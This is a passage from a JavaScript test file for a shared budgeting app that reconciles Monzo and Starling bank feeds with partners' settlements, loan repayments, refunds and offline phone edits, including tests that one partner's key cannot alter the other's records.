  // the same paid a day after both were due: reading both sides again changes nothing (her bank's payment never comes
  // back as a £610 payment to check, nor moves the rent share's day)
  NOW = RealDate.parse("2026-12-16T12:00:00Z");
  const G2 = bankEnv(t => { t.loans[0].amount = 1200; t.loans[0].repay = 110; t.loans[0].repayDay = "13"; t.loans[0].repayFrom = "2026-12-13"; });
  const s2 = {id: "sfi-late2", date: "2026-12-14", amount: 610, name: "Ethan Example"}, e2 = {id: "tx_late2", date: "2026-12-14", amount: -610, name: "SOPHIE EXAMPLE"};
  readS(G2, [s2]); readE(G2, [e2]); const b2 = snap(G2); NOW += 1000; readS(G2, [s2]); readE(G2, [e2]);
  ok("BOTH: an IOU repayment and a share paid together a day late, read again from both sides, changes nothing", snap(G2) === b2 && sets(G2).length === 1 && !liveTx(G2).length, {sets: sets(G2), tx: liveTx(G2)});
}
// ================= round 2 sweep 2: the last IOU repayment, paid at the usual amount =================
// An IOU of £599.92 repaid at £199.99 a month leaves £199.94 for the last one; a standing order pays £199.99
{
  const readE = (G, txns) => G.c.bankApply_("ethan", {provider: "monzo", accounts: [], txns: txns.map(t => Object.assign({acc: "acc_00009main", pending: false, declined: false, card: false, pot: "", load: false, category: "transfers"}, t))}, "2026-10-01", []);
  const readS = (G, txns) => G.c.bankApply_("sophie", {provider: "starling", accounts: [], txns: txns.map(t => Object.assign({acc: "sacc-0001", pending: false, declined: false, reversed: false, card: false, pot: "", load: false, category: "general"}, t))}, "2026-10-01", []);
  const live = r => !r.deleted && r.deleted !== "TRUE";
  const sets = G => grow(G, "settlements").filter(live), liveTx = G => grow(G, "transactions").filter(live).filter(r => r.bankId);
  const mut = (extra) => t => { t.loans[0].amount = 599.92; t.loans[0].repay = 199.99; t.loans[0].repayDay = "13"; t.loans[0].repayFrom = "2026-12-13"; t.settlements.push({id: "p1", date: "2026-12-13", from: "sophie", to: "ethan", amount: 199.99, loan: "sofa", key: "loan:sofa:2026-12-13"}, {id: "p2", date: "2027-01-13", from: "sophie", to: "ethan", amount: 199.99, loan: "sofa", key: "loan:sofa:2027-01-13"}); if (extra) extra(t); };
  const state = G => { G.c.CACHE_ = {}; const d = B.load(G.c.allTables_(), "2027-02-14"); return {left: B.loans(d, "ethan", "2027-02-14")[0].left, between: B.between(d, "ethan", "2027-02-14").net, give: B.todo(d, "ethan", "2027-02-14").filter(x => /^loanreturn:/.test(x.key || "")).map(x => x.what)}; };
  NOW = RealDate.parse("2027-02-14T12:00:00Z");
  const sLast = (a) => ({id: "sfi-last", date: "2027-02-13", amount: a, name: "Ethan Example"}), eLast = (a) => ({id: "tx_last", date: "2027-02-13", amount: -a, name: "SOPHIE EXAMPLE"});
  let G = bankEnv(mut()); readS(G, [sLast(199.99)]); readE(G, [eLast(199.99)]); let st = state(G);
  ok("LAST: the last repayment paid at the usual amount pays the IOU off, and the 5p over is to give back", sets(G).some(r => /sfi-last/.test(r.bankId) && r.loan === "sofa" && r.key === "loan:sofa:2027-02-13") && !liveTx(G).length && Math.abs(st.left + 0.05) < 0.001 && st.give.length === 1 && /£0\.05/.test(st.give[0]) && Math.abs(st.between) < 0.001, {sets: sets(G), st});
  G = bankEnv(mut()); readS(G, [sLast(699.99)]); readE(G, [eLast(699.99)]); st = state(G);
  ok("LAST: the last repayment at the usual amount with the rent share is both, not £699.99 of settling up", sets(G).some(r => /sfi-last/.test(r.bankId) && r.loan === "sofa" && Math.abs(r.amount - 199.99) < 0.001) && Math.abs(st.between) < 0.001 && Math.abs(st.left + 0.05) < 0.001, {sets: sets(G), st});
  G = bankEnv(mut(t => t.settlements.push({id: "tick", date: "2027-02-13", from: "sophie", to: "ethan", amount: 199.94, loan: "sofa", key: "loan:sofa:2027-02-13", by: "sophie"})));
  readS(G, [sLast(199.99)]); readE(G, [eLast(199.99)]); st = state(G);
  ok("LAST: ticked on her phone for the £199.94 left, the bank's £199.99 is that tick (at the bank's amount), not part of the rent share", sets(G).length === 3 && sets(G).find(r => r.id === "tick").bankId.split(",").sort().join(",") === "ethan:tx_last,sophie:sfi-last" && Math.abs(sets(G).find(r => r.id === "tick").amount - 199.99) < 0.001 && Math.abs(st.between) < 0.001, {sets: sets(G), st});
  // not a repayment earlier in the plan, nor more than a pound over
  G = bankEnv(mut()); readS(G, [sLast(201)]);
  ok("LAST: an amount that isn't the IOU's usual one isn't taken for its last repayment", !sets(G).some(r => /sfi-last/.test(r.bankId) && r.loan === "sofa"), sets(G));
}
// ================= round 2 sweep 2: every one of Ethan's rows, changed and deleted with Sophie's key =================
// Nothing of his changes, and what the phone is told is in plain words (no tab or column names, no person ids)
{
  NOW = RealDate.parse("2026-12-16T12:00:00Z");
  const G = bankEnv(t => {
    t.transactions.push({id: "e-priv-tx", date: "2026-12-10", person: "ethan", amount: 33.33, budget: "e-fun", account: "e-main", note: "Private shop", source: "app"});
    t.moves.push({id: "e-priv-mv", date: "2026-12-10", person: "ethan", from: "e-main", to: "e-car", amount: 77.77, key: "bank:x"});
    t.settings.push({id: "ethan:bank.rule.privateshop", person: "ethan", key: "bank.rule.privateshop", value: "e-fun"});
    t.gifts = [{id: "e-gift", person: "ethan", name: "A gift", occasion: "Birthday", date: "2027-01-01", limit: 50}];
    t.cooldown = [{id: "e-cool", person: "ethan", name: "A thing", price: 99, source: "e-fun", days: 7, date: "2026-12-10", status: "cooling"}];
    t.challenges = [{id: "e-chal", person: "ethan", date: "2026-12-10", key: "pay:x", amount: 5, note: "Why", status: "open"}];
    t.valuations.push({id: "e-val-priv", account: "e-car", date: "2026-12-10", amount: 1234.56});
    t.amounts.push({id: "e-amt-priv", item: "e-phone", start: "2026-12-01", amount: 25});
    t.exceptions.push({id: "x-e-phone-2026-12-05-skip", item: "e-phone", date: "2026-12-05", action: "skip"});
    t.settlements.push({id: "set-sx", date: "2026-12-10", from: "sophie", to: "ethan", amount: 12, key: ""});
  });
  const tabs = ["people", "accounts", "income", "bills", "budgets", "transfers", "transactions", "moves", "settlements", "valuations", "amounts", "exceptions", "settings", "gifts", "cooldown", "challenges"];
  const his = r => ["person", "owner"].some(k => r[k] === "ethan") || (r.id === "ethan") || (r.account && /^e-/.test(r.account) && r.amount !== undefined && !r.person) || (r.item && /^e-/.test(r.item)) || (r.from === "ethan" && r.to === "sophie");
  G.call({key: G.kS, full: true});   // (the first sync dates the rows the test put in the sheet)
  const plainRows = t => JSON.stringify(grow(G, t).filter(his).map(r => { const o = Object.assign({}, r); delete o.updated; delete o.by; return o; }));
  const before = {}; tabs.forEach(t => before[t] = plainRows(t));
  const errors = [];
  tabs.forEach(t => grow(G, t).filter(his).forEach(r => {
    const row = Object.assign({}, r, {note: "changed", name: "changed", amount: 1, value: "changed"}); delete row._row;
    [G.call({key: G.kS, ops: [{op: "put", table: t, row: row}]}), G.call({key: G.kS, ops: [{op: "delete", table: t, id: r.id}]})].forEach(j => (j.rejected || []).forEach(x => errors.push(x.error)));
  }));
  // and new rows that name his accounts
  [{table: "transactions", row: {id: "t-r2-a", date: "2026-12-12", person: "sophie", amount: 5, account: "e-main", note: "x"}}, {table: "settlements", row: {id: "set-r2-b", date: "2026-12-12", from: "ethan", to: "sophie", amount: 5, fromAccount: "e-main"}}, {table: "nope", row: {id: "z"}}, {table: "meta", row: {id: "z"}}].forEach(op => (G.call({key: G.kS, ops: [Object.assign({op: "put"}, op)]}).rejected || []).forEach(x => errors.push(x.error)));
  ok("PLAIN: nothing of Ethan's changes with Sophie's key, whatever she sends", tabs.every(t => before[t] === plainRows(t)), tabs.filter(t => before[t] !== plainRows(t)));
  const internal = /\((people|accounts|income|bills|budgets|transfers|transactions|moves|settlements|valuations|amounts|exceptions|settings|gifts|cooldown|challenges|account|fromAccount|toAccount|creditAccount|from|to|meta|note)\)|\bnope\b|\bmeta\b/;
  ok("PLAIN: every refusal is in plain words, with no tab or column names", errors.length > 20 && !errors.some(e => internal.test(e)), [...new Set(errors)].filter(e => internal.test(e)));
  ok("PLAIN: and says what it was", errors.some(e => /You can't change that payment$/.test(e)) && errors.some(e => /You can't change that bill$/.test(e)) && errors.some(e => /isn't one of your accounts$/.test(e)), [...new Set(errors)]);
  const rl = G.call({key: G.kS, action: "settle.retag", id: "set-sx", as: "loan", loan: "nope"}), rs = G.call({key: G.kS, action: "settle.retag", id: "set-sx", as: "shop", tx: "e-priv-tx"});
  ok("PLAIN: putting a payment right names people, not their ids", /Sophie owes Ethan/.test(rl.error) && /payment Ethan made/.test(rs.error) && !/\b(ethan|sophie)\b/.test(rl.error + rs.error), [rl.error, rs.error]);
}
// ================= round 2 sweep 2: a phone whose clock is ahead of the sheet's =================
// Two edits made offline on a phone 10 minutes fast, while the other phone changed the same payment: the second edit
// used the phone's own time as the sheet's, so the whole row was written and the other phone's change was undone
{
  const app = fs.readFileSync(path.join(__dirname, "../app.js"), "utf8");
  const src = app.slice(app.indexOf("  function upsert(t, row) {"), app.indexOf("  function del(t, id, quiet, ifBankId) {"));
  NOW = RealDate.parse("2026-11-17T12:00:00Z");
  const G = bankEnv(); let clock = NOW;
  const tick = ms => { clock += ms; NOW = clock; };
  const phoneAt = (key, who, skew) => {
    const ctx = {S: {data: {queue: [], tables: {}}}, demoOn: () => false, persist: () => {}, syncSoon: () => {}, dirty: () => {}, render: () => {}, me: () => who, Date: {now: () => clock + skew}, JSON, Object};
    ctx.tables = () => ctx.S.data.tables; vm.createContext(ctx); vm.runInContext(src + "\nthis.put = put;", ctx);
    ctx.sync = () => { const j = G.call({key: key, full: true, ops: ctx.S.data.queue.splice(0)}); ctx.S.data.tables = JSON.parse(JSON.stringify(j.rows)); return j; };
    ctx.edit = (id, f) => { const x = Object.assign({}, ctx.S.data.tables.transactions.find(r => r.id === id), f); ctx.put("transactions", x, true); };
    return ctx;
  };
  G.call({key: G.kE, ops: [{op: "put", table: "transactions", row: {id: "t-skew", date: "2026-11-10", person: "ethan", amount: 20, budget: "e-fun", account: "e-main", split: "half", note: "Dinner"}}]});
  const fast = phoneAt(G.kE, "ethan", 10 * 60000), other = phoneAt(G.kE, "ethan", 0); fast.sync(); other.sync();
  fast.edit("t-skew", {note: "Dinner out"}); tick(60000); fast.edit("t-skew", {amount: 22});
  tick(60000); other.edit("t-skew", {budget: "e-food-b"}); other.sync();
  tick(60000); fast.sync();
  const r = rows(G, "transactions").find(x => x.id === "t-skew");
  ok("SKEW: two offline edits on a phone with a fast clock keep the other phone's change in between", r.budget === "e-food-b" && r.note === "Dinner out" && +r.amount === 22, {note: r.note, amount: r.amount, budget: r.budget});
  // and a row this phone made and changed again before it was sent is still all its own
  fast.put("transactions", {id: "t-skew2", date: "2026-11-11", person: "ethan", amount: 5, budget: "e-fun", account: "e-main", note: "Bus"}, true); fast.edit("t-skew2", {amount: 6}); fast.sync();
  const r2 = rows(G, "transactions").find(x => x.id === "t-skew2");
  ok("SKEW: a new row changed again before it was sent is saved as it ended up", r2 && +r2.amount === 6 && r2.note === "Bus" && r2._base === undefined, r2);
}
// ================= round 2 sweep 2: shops learned from payments you logged, or Peckish did =================
// A payment you logged ("Lunch") that the bank then linked keeps your note, so moving it taught Budgie "lunch", which no
// bank payment is ever called; a Peckish shop ("Farm Shop (Peckish)") taught "farm shop peckish". Neither ever matched.
{
  NOW = RealDate.parse("2026-11-17T12:00:00Z");
  const card = (id, date, amount, name, category) => ({id, date, amount, name, category: category || "general", acc: "acc_00009main", pending: false, declined: false, card: true, pot: "", load: false});
  const readE = (G, txns) => G.c.bankApply_("ethan", {provider: "monzo", accounts: [], txns}, "2026-10-01", []);
  const G = bankEnv(t => {
    t.transactions.push({id: "app-lunch", date: "2026-11-10", person: "ethan", amount: 6.5, budget: "e-fun", account: "e-main", note: "Lunch", source: "app"});
    t.transactions.push({id: "t-pk-farm", date: "2026-11-11", person: "ethan", amount: 14, budget: "e-food-b", account: "", note: "Farm Shop (Peckish)", source: "peckish", review: false});
  });
  readE(G, [card("tx_pret", "2026-11-10", 6.5, "PRET A MANGER", "eating_out")]);
  const lunch = rows(G, "transactions").find(r => r.id === "app-lunch");
  ok("SHOP: a payment you logged keeps your note, with the bank's name beside it once they're linked", lunch.bankId === "tx_pret" && lunch.note === "Lunch" && lunch.bankName === "PRET A MANGER", lunch);
  const mine = G.call({key: G.kE, full: true}).rows.transactions.find(r => r.id === "app-lunch");
  ok("SHOP: your phone gets the bank's name", mine && mine.bankName === "PRET A MANGER");
  // a phone can't set it
  G.call({key: G.kE, ops: [{op: "put", table: "transactions", row: Object.assign({}, mine, {bankName: "Somewhere else"})}]});
  ok("SHOP: only the bank feed sets the bank's name", rows(G, "transactions").find(r => r.id === "app-lunch").bankName === "PRET A MANGER");
  // the app's shop for it is the bank's name, the same key the bank feed uses
  const app = fs.readFileSync(path.join(__dirname, "../app.js"), "utf8");
  const ctx = {}; vm.createContext(ctx); vm.runInContext(app.slice(app.indexOf("  function merchantKey(name) {"), app.indexOf("  function reviewSave(")) + "\nthis.shopKey = shopKey; this.merchantKey = merchantKey;", ctx);
  ok("SHOP: the app learns the bank's name for a payment you logged", ctx.shopKey({note: "Lunch", bankName: "PRET A MANGER"}) === "pret a manger" && ctx.shopKey({note: "Tesco"}) === "tesco");
  const names = ["TESCO STORES 2345", "Sainsbury's", "Farm Shop (Peckish)", "Uber *Eats", "AMZN Mktp UK", "Co-op Food", "12345678", "Boots UK Ltd", "www.example.com"];
  ok("SHOP: the app and the bank feed turn a shop's name into the same key (Peckish's mark left out)", names.every(n => ctx.merchantKey(n) === G.c.bankMerchantKey_(n)) && ctx.merchantKey("Farm Shop (Peckish)") === "farm shop", names.map(n => [ctx.merchantKey(n), G.c.bankMerchantKey_(n)]));
  // the shop's history: the next bank payment at each goes where the one you filed did (not the bank's category)
  G.call({key: G.kE, ops: [{op: "put", table: "transactions", row: {id: "app-lunch", budget: "e-food-b", review: false}}]});
  readE(G, [card("tx_pret2", "2026-11-14", 7.25, "PRET A MANGER", "shopping"), card("tx_farm2", "2026-11-15", 18, "FARM SHOP", "shopping")]);
  const pret2 = rows(G, "transactions").find(r => r.bankId === "tx_pret2"), farm2 = rows(G, "transactions").find(r => r.bankId === "tx_farm2");
  ok("SHOP: the next payment at a shop you filed by hand goes where you filed it", pret2 && pret2.budget === "e-food-b", pret2);
  ok("SHOP: and so does one at a shop Peckish logged", farm2 && farm2.budget === "e-food-b", farm2);
  // your partner sees the note, not the bank's name, on a shared one
  G.call({key: G.kE, ops: [{op: "put", table: "transactions", row: {id: "app-lunch", split: "half"}}]});
  const hers = G.call({key: G.kS, full: true}).rows.transactions.find(r => r.id === "app-lunch");
  ok("SHOP: your partner gets the note you gave a shared payment, not the bank's name for it", hers && hers.note === "Lunch" && !hers.bankName, hers);
}
// ================= round 2 sweep 2: a hold that settles under another name and amount =================
{
  NOW = RealDate.parse("2026-11-17T12:00:00Z");
  const card = (id, date, amount, name, category, extra) => Object.assign({id, date, amount, name, category: category || "general", acc: "acc_00009main", pending: false, declined: false, card: true, pot: "", load: false}, extra || {});
  const readE = (G, txns) => G.c.bankApply_("ethan", {provider: "monzo", accounts: [], txns}, "2026-10-14", []);
  const G = bankEnv(t => { t.settings.push({id: "ethan:bank.rule.amazon", person: "ethan", key: "bank.rule.amazon", value: "e-food-b"}); });
  readE(G, [card("tx_amz", "2026-11-15", 10, "AMZN MKTP UK*AB12CD", "shopping", {pending: true}), card("tx_cafe", "2026-11-15", 4, "SQ *CAFE 123", "general", {pending: true}), card("tx_kept", "2026-11-15", 9, "PAYPAL *SHOP", "general", {pending: true})]);
  const get = id => rows(G, "transactions").find(x => x.bankId === id);
  ok("RENAME: a hold comes in under the name the bank gives it then", get("tx_amz").note === "AMZN MKTP UK*AB12CD" && get("tx_amz").budget === "e-fun" && get("tx_amz").review === true, get("tx_amz"));
  // he checks the café as food, and renames the PayPal one himself
  G.call({key: G.kE, ops: [{op: "put", table: "transactions", row: {id: get("tx_cafe").id, budget: "e-food-b", review: false}}, {op: "put", table: "transactions", row: {id: get("tx_kept").id, note: "Birthday present"}}]});
  readE(G, [card("tx_amz", "2026-11-15", 12.5, "Amazon", "shopping"), card("tx_cafe", "2026-11-15", 4.2, "Corner Cafe", "eating_out"), card("tx_kept", "2026-11-15", 9, "Etsy", "general")]);
  const amz = get("tx_amz"), cafe = get("tx_cafe"), kept = get("tx_kept");
  ok("RENAME: settled under another name, it takes the bank's new name and is filed by it (a rule for Amazon), at the settled amount", amz.note === "Amazon" && amz.amount === 12.5 && amz.budget === "e-food-b" && amz.review === false, amz);
  ok("RENAME: one already checked takes the new name but stays where it was put", cafe.note === "Corner Cafe" && cafe.budget === "e-food-b" && cafe.review === false && cafe.amount === 4.2, cafe);
  ok("RENAME: a note you wrote yourself is kept, with the bank's name beside it", kept.note === "Birthday present" && kept.bankName === "Etsy", kept);
  const before = JSON.stringify(rows(G, "transactions").map(r => [r.id, r.note, r.budget, r.review, r.updated]));
  readE(G, [card("tx_amz", "2026-11-15", 12.5, "Amazon", "shopping"), card("tx_cafe", "2026-11-15", 4.2, "Corner Cafe", "eating_out"), card("tx_kept", "2026-11-15", 9, "Etsy", "general")]);
  ok("RENAME: reading it again changes nothing", JSON.stringify(rows(G, "transactions").map(r => [r.id, r.note, r.budget, r.review, r.updated])) === before);
}
// ================= round 2 sweep 2: Starling's cancelled and retried payments =================
{
  NOW = RealDate.parse("2026-11-17T12:00:00Z");
  const G = bankEnv(), own = {"sacc-0001": true, "scat-0001": true};
  const item = (id, status, extra) => G.c.starlingTxn_(sfi(id, "2026-11-10", 2500, "OUT", Object.assign({status: status, source: "STANDING_ORDER", counterPartyType: "PAYEE", counterPartyName: "Gym Co"}, extra || {})), "sacc-0001", {}, own);
  const readS = (txns) => G.c.bankApply_("sophie", {provider: "starling", accounts: [], txns: txns}, "2026-10-14", []);
  const live = id => rows(G, "transactions").filter(r => r.bankId === id && r.deleted !== true && r.deleted !== "TRUE");
  readS([item("sfi-cx", "UPCOMING_CANCELLED")]);
  ok("CANCEL: a scheduled payment Starling cancelled never went, so it isn't a payment", !live("sfi-cx").length && item("sfi-cx", "UPCOMING_CANCELLED").declined === true);
  readS([item("sfi-cx2", "PENDING")]); readS([item("sfi-cx2", "UPCOMING_CANCELLED")]);
  ok("CANCEL: and one read before it was cancelled is taken off", !live("sfi-cx2").length);
  const rt = item("sfi-rt", "RETRYING", {source: "DIRECT_DEBIT", counterPartyName: "Water Co"});
  readS([rt]);
  ok("CANCEL: a direct debit Starling is trying again waits like a hold", rt.pending === true && live("sfi-rt").length === 1 && !!(G.c.bankStatus_("sophie").pending || {})["sfi-rt"]);
}
// ================= round 2 sweep 2: a pot matched to the main account the current account already stands for =================
{
  freshMonzo(); NOW = RealDate.parse("2026-11-17T12:00:00Z"); monzo.txns = monzoData(planned);
  const G = bankEnv();
  connectMonzo(G, {pot_bills: "e-bills"});
  const r = G.call({key: G.kE, action: "bank.map", extId: "pot_food", account: "e-main"});
  ok("MAINMAP: a pot can't be matched to the main account while the current account stands for it (both balances, and moves from it to itself)", r.ok === false && /Main account is already matched to Monzo current account\. Choose a different one\.$/.test(r.error) && G.c.bankStatusFor_("ethan").accounts.find(a => a.extId === "pot_food").mappedTo === null, r);
  ok("MAINMAP: the current account itself can be matched to it", G.call({key: G.kE, action: "bank.map", extId: "acc_00009main", account: "e-main"}).ok === true);
  ok("MAINMAP: and once the current account is matched elsewhere, the main account is free", G.call({key: G.kE, action: "bank.map", extId: "acc_00009main", account: ""}).ok === true && G.call({key: G.kE, action: "bank.map", extId: "pot_food", account: "e-main"}).ok === true);
}
// ================= round 3 sweep 2: a payment between you under a name that isn't your partner's =================
// Her bank says "Ethan Example" (his id is in it); his says "MISS S EXAMPLE" (hers isn't). Her feed takes it as
// settling up; his read finds her settlement for it, whichever side reads first, rather than "other money in" to check.
{
  const readE = (G, txns) => G.c.bankApply_("ethan", {provider: "monzo", accounts: [], txns: txns.map(t => Object.assign({acc: "acc_00009main", pending: false, declined: false, card: false, pot: "", load: false, category: "transfers"}, t))}, "2026-10-01", []);
  const readS = (G, txns) => G.c.bankApply_("sophie", {provider: "starling", accounts: [], txns: txns.map(t => Object.assign({acc: "sacc-0001", pending: false, declined: false, reversed: false, card: false, pot: "", load: false, category: "general"}, t))}, "2026-10-01", []);
  const live = r => !r.deleted && r.deleted !== "TRUE";
  const sets = G => grow(G, "settlements").filter(live), liveTx = G => grow(G, "transactions").filter(live).filter(r => r.bankId);
  const snap = G => JSON.stringify(["transactions", "settlements", "exceptions", "moves"].map(t => grow(G, t).map(r => [r.id, r.deleted, r.amount, r.bankId, r.updated])));
  NOW = RealDate.parse("2026-12-20T12:00:00Z");
  const sOut = {id: "sfi-miss", date: "2026-12-19", amount: 37.25, name: "Ethan Example"}, eIn = {id: "tx_miss", date: "2026-12-19", amount: -37.25, name: "MISS S EXAMPLE"};
  [["her side first", (G) => { readS(G, [sOut]); readE(G, [eIn]); }], ["his side first", (G) => { readE(G, [eIn]); readS(G, [sOut]); NOW += 1000; readE(G, [eIn]); }]].forEach(([how, run]) => {
    const G = bankEnv(); run(G);
    const st = sets(G);
    ok("UNNAMED (" + how + "): one settlement, from both banks", st.length === 1 && st[0].from === "sophie" && st[0].to === "ethan" && Math.abs(st[0].amount - 37.25) < 0.001 && String(st[0].bankId).split(",").sort().join(",") === "ethan:tx_miss,sophie:sfi-miss", st);
    ok("UNNAMED (" + how + "): nothing left as other money in to check", !liveTx(G).some(r => r.bankId === "tx_miss"), liveTx(G));
    G.c.CACHE_ = {}; const d = B.load(G.c.allTables_(), "2026-12-20");
    ok("UNNAMED (" + how + "): between you, it's counted once", Math.abs(B.between(d, "ethan", "2026-12-20").net - B.between(d, "sophie", "2026-12-20").net * -1) < 0.001, [B.between(d, "ethan", "2026-12-20").net, B.between(d, "sophie", "2026-12-20").net]);
    const before = snap(G); NOW += 1000; readS(G, [sOut]); readE(G, [eIn]);
    const after = snap(G); ok("UNNAMED (" + how + "): reading both again changes nothing", after === before, (() => { const a = JSON.parse(before), b = JSON.parse(after); const out = []; a.forEach((t, i) => { const bs = JSON.stringify(b[i]); t.forEach(r => { if (!bs.includes(JSON.stringify(r))) out.push(["before", i, r]); }); b[i].forEach(r => { if (!JSON.stringify(t).includes(JSON.stringify(r))) out.push(["after", i, r]); }); }); return out; })());
  });
  // money in under another name with nothing from her bank: still other money in to check (a friend paying him back)
  {
    const G = bankEnv(); readE(G, [eIn]);
    ok("UNNAMED: with nothing from her bank it's still other money in to check", !sets(G).length && liveTx(G).some(r => r.bankId === "tx_miss" && r.review));
  }
  // a settlement she logged on her phone (not her bank feed) can't turn his money in into settling up
  {
    const G = bankEnv(); G.call({key: G.kS, ops: [{op: "put", table: "settlements", row: {id: "s-phone", date: "2026-12-19", from: "sophie", to: "ethan", amount: 37.25}}]});
    readE(G, [eIn]);
    ok("UNNAMED: one she only logged on her phone doesn't take it", liveTx(G).some(r => r.bankId === "tx_miss") && !String((sets(G).find(s => s.id === "s-phone") || {}).bankId || "").includes("ethan:"), {tx: liveTx(G), sets: sets(G)});
  }
  // the other way: he pays her under a name that isn't hers, and her bank took it first
  {
    const G = bankEnv(); readS(G, [{id: "sfi-in", date: "2026-12-19", amount: -18.4, name: "ETHAN EXAMPLE"}]); readE(G, [{id: "tx_out", date: "2026-12-19", amount: 18.4, name: "S EXAMPLE"}]);
    const st = sets(G);
    ok("UNNAMED: his payment out to her under another name is the settlement her bank made, not spending", st.length === 1 && st[0].from === "ethan" && st[0].to === "sophie" && String(st[0].bankId).split(",").sort().join(",") === "ethan:tx_out,sophie:sfi-in" && !liveTx(G).some(r => r.bankId === "tx_out"), {st, tx: liveTx(G)});
  }
}
// ================= round 3 sweep 2: a same-day full refund the bank lists before its payment =================
{
  const readE = (G, txns) => G.c.bankApply_("ethan", {provider: "monzo", accounts: [], txns: txns.map(t => Object.assign({acc: "acc_00009main", pending: false, declined: false, card: true, pot: "", load: false, category: "shopping"}, t))}, "2026-10-01", []);
  const live = r => !r.deleted && r.deleted !== "TRUE";
  const tx = (G, id) => grow(G, "transactions").filter(live).find(r => String(r.bankId) === id);
  NOW = RealDate.parse("2026-12-20T12:00:00Z");
  [["refund listed first", [{id: "tx_ref1", date: "2026-12-19", amount: -24.99, name: "Shoe Shop"}, {id: "tx_buy1", date: "2026-12-19", amount: 24.99, name: "Shoe Shop"}]],
   ["payment listed first", [{id: "tx_buy1", date: "2026-12-19", amount: 24.99, name: "Shoe Shop"}, {id: "tx_ref1", date: "2026-12-19", amount: -24.99, name: "Shoe Shop"}]]].forEach(([how, list]) => {
    const G = bankEnv(); readE(G, list);
    const buy = tx(G, "tx_buy1"), ref = tx(G, "tx_ref1");
    ok("REFUND1ST (" + how + "): the refund is that payment's, same budget, nothing to check", buy && ref && ref.refundOf === buy.id && ref.budget === buy.budget && !(ref.review === true || ref.review === "TRUE"), [buy, ref]);
    const before = JSON.stringify(grow(G, "transactions").map(r => [r.id, r.refundOf, r.deleted, r.review])); NOW += 1000; readE(G, list);
    ok("REFUND1ST (" + how + "): reading again changes nothing", JSON.stringify(grow(G, "transactions").map(r => [r.id, r.refundOf, r.deleted, r.review])) === before);
  });
  // a refund with no payment for it in the read stays a refund to check
  const G = bankEnv(); readE(G, [{id: "tx_ref2", date: "2026-12-19", amount: -9.5, name: "Book Shop"}, {id: "tx_buy2", date: "2026-12-19", amount: 12, name: "Book Shop"}]);
  ok("REFUND1ST: a part refund isn't taken for the whole payment's", !tx(G, "tx_ref2").refundOf);
}

// ================= round 3 sweep 1: a loan from someone outside Budgie (a car loan from Dad) =================
// The standing order is the repayment, by its amount on the day (3 days either way), and better still by name: it's kept
// as a repayment on the loan, never spending, whatever an earlier read or "I've paid it" on the phone already said.
{
  const readE = (G, txns) => G.c.bankApply_("ethan", {provider: "monzo", accounts: [], txns: txns.map(t => Object.assign({acc: "acc_00009main", pending: false, declined: false, card: false, pot: "", load: false, category: "transfers"}, t))}, "2026-10-01", []);
  const live = r => !r.deleted && r.deleted !== "TRUE";
  const sets = G => grow(G, "settlements").filter(live), liveTx = G => grow(G, "transactions").filter(live).filter(r => r.bankId);
  const car = t => { t.loans.push({id: "carloan", lender: "out:Dad", borrower: "ethan", name: "Car", amount: 3600, date: "2026-11-20", repay: 300, repayFrom: "2026-12-01", repayDay: "1"}); };
  const loanOf = (G, day) => B.loans(B.load(Object.fromEntries(["people", "accounts", "income", "bills", "budgets", "splits", "transfers", "transactions", "moves", "settlements", "loans", "loanItems", "goals", "valuations", "amounts", "exceptions", "settings"].map(t => [t, grow(G, t)])), day), "ethan", day).find(l => l.id === "carloan");
  NOW = RealDate.parse("2026-12-03T12:00:00Z");
  let G = bankEnv(car);
  readE(G, [{id: "tx_dad1", date: "2026-12-01", amount: 300, name: "MR J EXAMPLE"}]);
  let st = sets(G).filter(x => x.loan === "carloan"), l = loanOf(G, "2026-12-03");
  ok("OUTLOAN: the standing order to Dad is December's repayment, not spending", st.length === 1 && st[0].to === "out:Dad" && st[0].from === "ethan" && st[0].key === "loan:carloan:2026-12-01" && Math.abs(st[0].amount - 300) < 0.001 && !liveTx(G).some(r => r.bankId === "tx_dad1"), {st, tx: liveTx(G).map(r => [r.bankId, r.amount])});
  ok("OUTLOAN: the loan shows it paid", l && Math.abs(l.paid - 300) < 0.001 && Math.abs(l.left - 3300) < 0.001, l && [l.paid, l.left]);
  readE(G, [{id: "tx_dad1", date: "2026-12-01", amount: 300, name: "MR J EXAMPLE"}]);
  ok("OUTLOAN: read again, it's still one repayment", sets(G).filter(x => x.loan === "carloan").length === 1 && !liveTx(G).some(r => r.bankId === "tx_dad1"));
  // (a payment of another amount to the same person isn't a repayment: it's a payment, as any other)
  readE(G, [{id: "tx_dad2", date: "2026-12-02", amount: 45, name: "MR J EXAMPLE"}]);
  ok("OUTLOAN: another amount is an ordinary payment", liveTx(G).some(r => r.bankId === "tx_dad2") && sets(G).filter(x => x.loan === "carloan").length === 1);
  // (ticked "I've paid it" on the phone first: the bank's payment is that one, not a second repayment)
  NOW = RealDate.parse("2027-01-02T12:00:00Z");
  G = bankEnv(t => { car(t); t.settlements.push({id: "set-phone", date: "2027-01-01", from: "ethan", to: "out:Dad", amount: 300, loan: "carloan", key: "loan:carloan:2027-01-01"}); });
  readE(G, [{id: "tx_dad3", date: "2027-01-01", amount: 300, name: "MR J EXAMPLE"}]);
  st = sets(G).filter(x => x.loan === "carloan");
  ok("OUTLOAN: ticked on the phone, the bank's payment is that repayment", st.length === 1 && st[0].id === "set-phone" && st[0].bankId === "ethan:tx_dad3" && !liveTx(G).some(r => r.bankId === "tx_dad3"), {st, tx: liveTx(G).map(r => [r.bankId, r.amount])});
  // (taken off by you, it's an ordinary payment the next time the bank is read)
  NOW = RealDate.parse("2026-12-03T12:00:00Z");
  G = bankEnv(car); readE(G, [{id: "tx_dad1", date: "2026-12-01", amount: 300, name: "MR J EXAMPLE"}]);
  const sid = sets(G).find(x => x.loan === "carloan").id; G.call({key: G.kE, ops: [{op: "put", table: "settlements", row: {id: sid, deleted: true}}]});
  readE(G, [{id: "tx_dad1", date: "2026-12-01", amount: 300, name: "MR J EXAMPLE"}]);
  ok("OUTLOAN: a repayment you took off is a payment again", !sets(G).some(x => x.loan === "carloan") && liveTx(G).some(r => r.bankId === "tx_dad1"), {sets: sets(G), tx: liveTx(G).map(r => r.bankId)});
}
// ================= 2.7.1: money moved to and from your own Spaces, filed as a move =================
// A move to a Space Starling lists by the Space's name (not its id) is that Space's move. A payment filed as "Moved to my
// Rent & bills Space" is remembered for its name, so the next one (out, or back in) is that move again, never spending.
{
  NOW = RealDate.parse("2026-12-20T12:00:00Z");
  const names = {"rent and bills": "goal-rent"}, own = {"sacc-0001": true, "scat-0001": true};
